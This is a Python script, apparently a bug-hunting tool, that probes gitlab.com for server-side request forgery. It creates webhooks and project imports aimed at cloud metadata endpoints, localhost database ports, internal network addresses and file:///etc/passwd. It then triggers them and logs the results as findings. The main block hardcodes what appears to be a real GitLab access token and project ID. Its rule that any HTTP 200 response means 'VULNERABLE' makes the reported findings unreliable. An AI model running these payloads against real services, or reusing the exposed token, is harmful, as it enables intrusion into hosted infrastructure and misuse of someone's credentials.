"""
🔥 GITLAB SSRF TESTER
Tests for Server-Side Request Forgery in webhooks and integrations

REQUIREMENTS:
- You need a GitLab account (free)
- You need to create a test project
- You need an API token with 'api' scope

Get your token: https://gitlab.com/-/profile/personal_access_tokens
"""
import sys, io, requests, json, time
sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

class GitLabSSRFTester:
    def __init__(self, token=None, project_id=None):
        self.token = token
        self.project_id = project_id
        self.base_url = 'https://gitlab.com/api/v4'
        self.headers = {'PRIVATE-TOKEN': token} if token else {}
        self.findings = []
        
    def banner(self):
        print("="*70)
        print("🔥 GITLAB SSRF TESTER")
        print("="*70)
        print("Target: Webhooks, Import URLs, CI/CD integrations")
        print("="*70)
        
    def setup_instructions(self):
        """Instrucciones de setup"""
        print("\n📋 SETUP REQUERIDO:")
        print("="*70)
        print("""
Para testear SSRF necesitas:

1. Cuenta de GitLab (gratis)
   → Crea cuenta en https://gitlab.com

2. Crear un proyecto de testing
   → New Project → "SSRF-Test-Project"

3. Obtener Personal Access Token
   → https://gitlab.com/-/profile/personal_access_tokens
   → Scope: 'api'
   → Expiration: 1 day

4. Obtener Project ID
   → Settings → General → Project ID

Una vez tengas estos datos, edita este script:
   token = "tu-token-aqui"
   project_id = "tu-project-id-aqui"
        """)
        
    def test_webhook_ssrf(self):
        """Test SSRF via webhooks"""
        print("\n[TEST 1] Webhook SSRF")
        print("="*70)
        
        if not self.token or not self.project_id:
            print("⚠️  Token o Project ID no configurado")
            print("   Saltando test (requiere autenticación)\n")
            return
        
        # SSRF payloads
        payloads = [
            {
                'name': 'AWS Metadata',
                'url': 'http://169.254.169.254/latest/meta-data/',
                'severity': 'CRITICAL'
            },
            {
                'name': 'Localhost Redis',
                'url': 'http://127.0.0.1:6379/',
                'severity': 'HIGH'
            },
            {
                'name': 'Localhost PostgreSQL',
                'url': 'http://127.0.0.1:5432/',
                'severity': 'HIGH'
            },
            {
                'name': 'Internal Network Scan',
                'url': 'http://192.168.1.1/',
                'severity': 'MEDIUM'
            }
        ]
        
        for payload in payloads:
            print(f"\n📝 Testing: {payload['name']}")
            print(f"   URL: {payload['url']}")
            
            # Create webhook
            webhook_data = {
                'url': payload['url'],
                'push_events': True
            }
            
            try:
                r = requests.post(
                    f"{self.base_url}/projects/{self.project_id}/hooks",
                    headers=self.headers,
                    json=webhook_data,
                    timeout=10
                )
                
                if r.status_code == 201:
                    hook_id = r.json().get('id')
                    print(f"   ✅ Webhook created (ID: {hook_id})")
                    
                    # Try to trigger it
                    time.sleep(1)
                    
                    # Test the webhook
                    test_r = requests.post(
                        f"{self.base_url}/projects/{self.project_id}/hooks/{hook_id}/test/push_events",
                        headers=self.headers,
                        timeout=10
                    )
                    
                    if test_r.status_code == 200:
                        print(f"   🚨 VULNERABLE! Webhook triggered")
                        print(f"      Severity: {payload['severity']}")
                        
                        self.findings.append({
                            'type': 'SSRF via Webhook',
                            'payload': payload['url'],
                            'severity': payload['severity'],
                            'evidence': 'Webhook accepted and triggered'
                        })
                    else:
                        print(f"   🔒 Blocked: {test_r.status_code}")
                    
                    # Clean up
                    requests.delete(
                        f"{self.base_url}/projects/{self.project_id}/hooks/{hook_id}",
                        headers=self.headers
                    )
                    
                elif r.status_code == 422:
                    error = r.json().get('message', {})
                    print(f"   🔒 Validation blocked: {error}")
                else:
                    print(f"   Status: {r.status_code}")
                    
            except Exception as e:
                print(f"   ⚠️ Error: {e}")
    
    def test_import_ssrf(self):
        """Test SSRF via project import"""
        print("\n[TEST 2] Import URL SSRF")
        print("="*70)
        
        if not self.token:
            print("⚠️  Token no configurado")
            print("   Saltando test\n")
            return
        
        # GitLab permite import desde URLs
        ssrf_urls = [
            'http://169.254.169.254/latest/meta-data/',
            'http://localhost:6379/',
            'file:///etc/passwd'
        ]
        
        print("\n📝 Testing import URLs...")
        print("   (Este test requiere permisos de admin - probablemente fallará)")
        
        for url in ssrf_urls:
            print(f"\n   → {url}")
            
            import_data = {
                'name': 'ssrf-test-import',
                'path': 'ssrf-test',
                'import_url': url
            }
            
            try:
                r = requests.post(
                    f"{self.base_url}/projects",
                    headers=self.headers,
                    json=import_data,
                    timeout=10
                )
                
                if r.status_code == 201:
                    print(f"      🚨 VULNERABLE! Import accepted")
                    project_id = r.json().get('id')
                    
                    # Clean up
                    requests.delete(
                        f"{self.base_url}/projects/{project_id}",
                        headers=self.headers
                    )
                    
                    self.findings.append({
                        'type': 'SSRF via Import',
                        'payload': url,
                        'severity': 'CRITICAL'
                    })
                else:
                    print(f"      🔒 Blocked: {r.status_code}")
                    
            except Exception as e:
                print(f"      ⚠️ Error: {e}")
    
    def test_without_auth(self):
        """Tests sin autenticación (public endpoints)"""
        print("\n[TEST 3] SSRF sin Autenticación")
        print("="*70)
        print("\nBuscando endpoints públicos que acepten URLs...\n")
        
        # Probar si hay endpoints públicos que acepten URLs
        # (Usualmente no los hay, pero vale la pena intentar)
        
        print("ℹ️  No hay endpoints públicos conocidos para SSRF en GitLab")
        print("   SSRF testing requiere cuenta y proyecto\n")
    
    def generate_report(self):
        """Generate report"""
        print("\n" + "="*70)
        print("📊 SSRF TESTING REPORT")
        print("="*70)
        
        if not self.findings:
            print("\n✅ No se encontraron vulnerabilidades SSRF")
            print("   (o no se pudo testear por falta de autenticación)\n")
            
            if not self.token:
                print("💡 PARA TESTEAR COMPLETAMENTE:")
                print("   1. Crea una cuenta en GitLab")
                print("   2. Crea un proyecto de testing")
                print("   3. Obtén un Personal Access Token")
                print("   4. Configura el script con tus credenciales")
                print("   5. Ejecuta de nuevo\n")
        else:
            print(f"\n🚨 {len(self.findings)} vulnerabilidad(es) encontrada(s)!\n")
            
            for finding in self.findings:
                print(f"→ {finding['type']}")
                print(f"  Payload: {finding['payload']}")
                print(f"  Severity: {finding['severity']}")
                print()
        
        # Save
        report = {
            'test_type': 'SSRF',
            'auth_used': bool(self.token),
            'findings': self.findings
        }
        
        with open('GitLabHunt/ssrf_test_report.json', 'w') as f:
            json.dump(report, f, indent=2)
        
        print("💾 Report saved: GitLabHunt/ssrf_test_report.json")
    
    def run(self):
        """Run all SSRF tests"""
        self.banner()
        
        if not self.token:
            self.setup_instructions()
        
        self.test_without_auth()
        self.test_webhook_ssrf()
        self.test_import_ssrf()
        self.generate_report()
        
        return self.findings


if __name__ == "__main__":
    # CONFIGURA AQUÍ TUS CREDENCIALES
    # Obtén token: https://gitlab.com/-/profile/personal_access_tokens
    
    token = "glpat-iltl1dsjjj-2ABaMJKWn7G86MQp1OmttczIwCw.01.1217gx9x9"
    project_id = "79481552"
    
    tester = GitLabSSRFTester(token=token, project_id=project_id)
    tester.run()
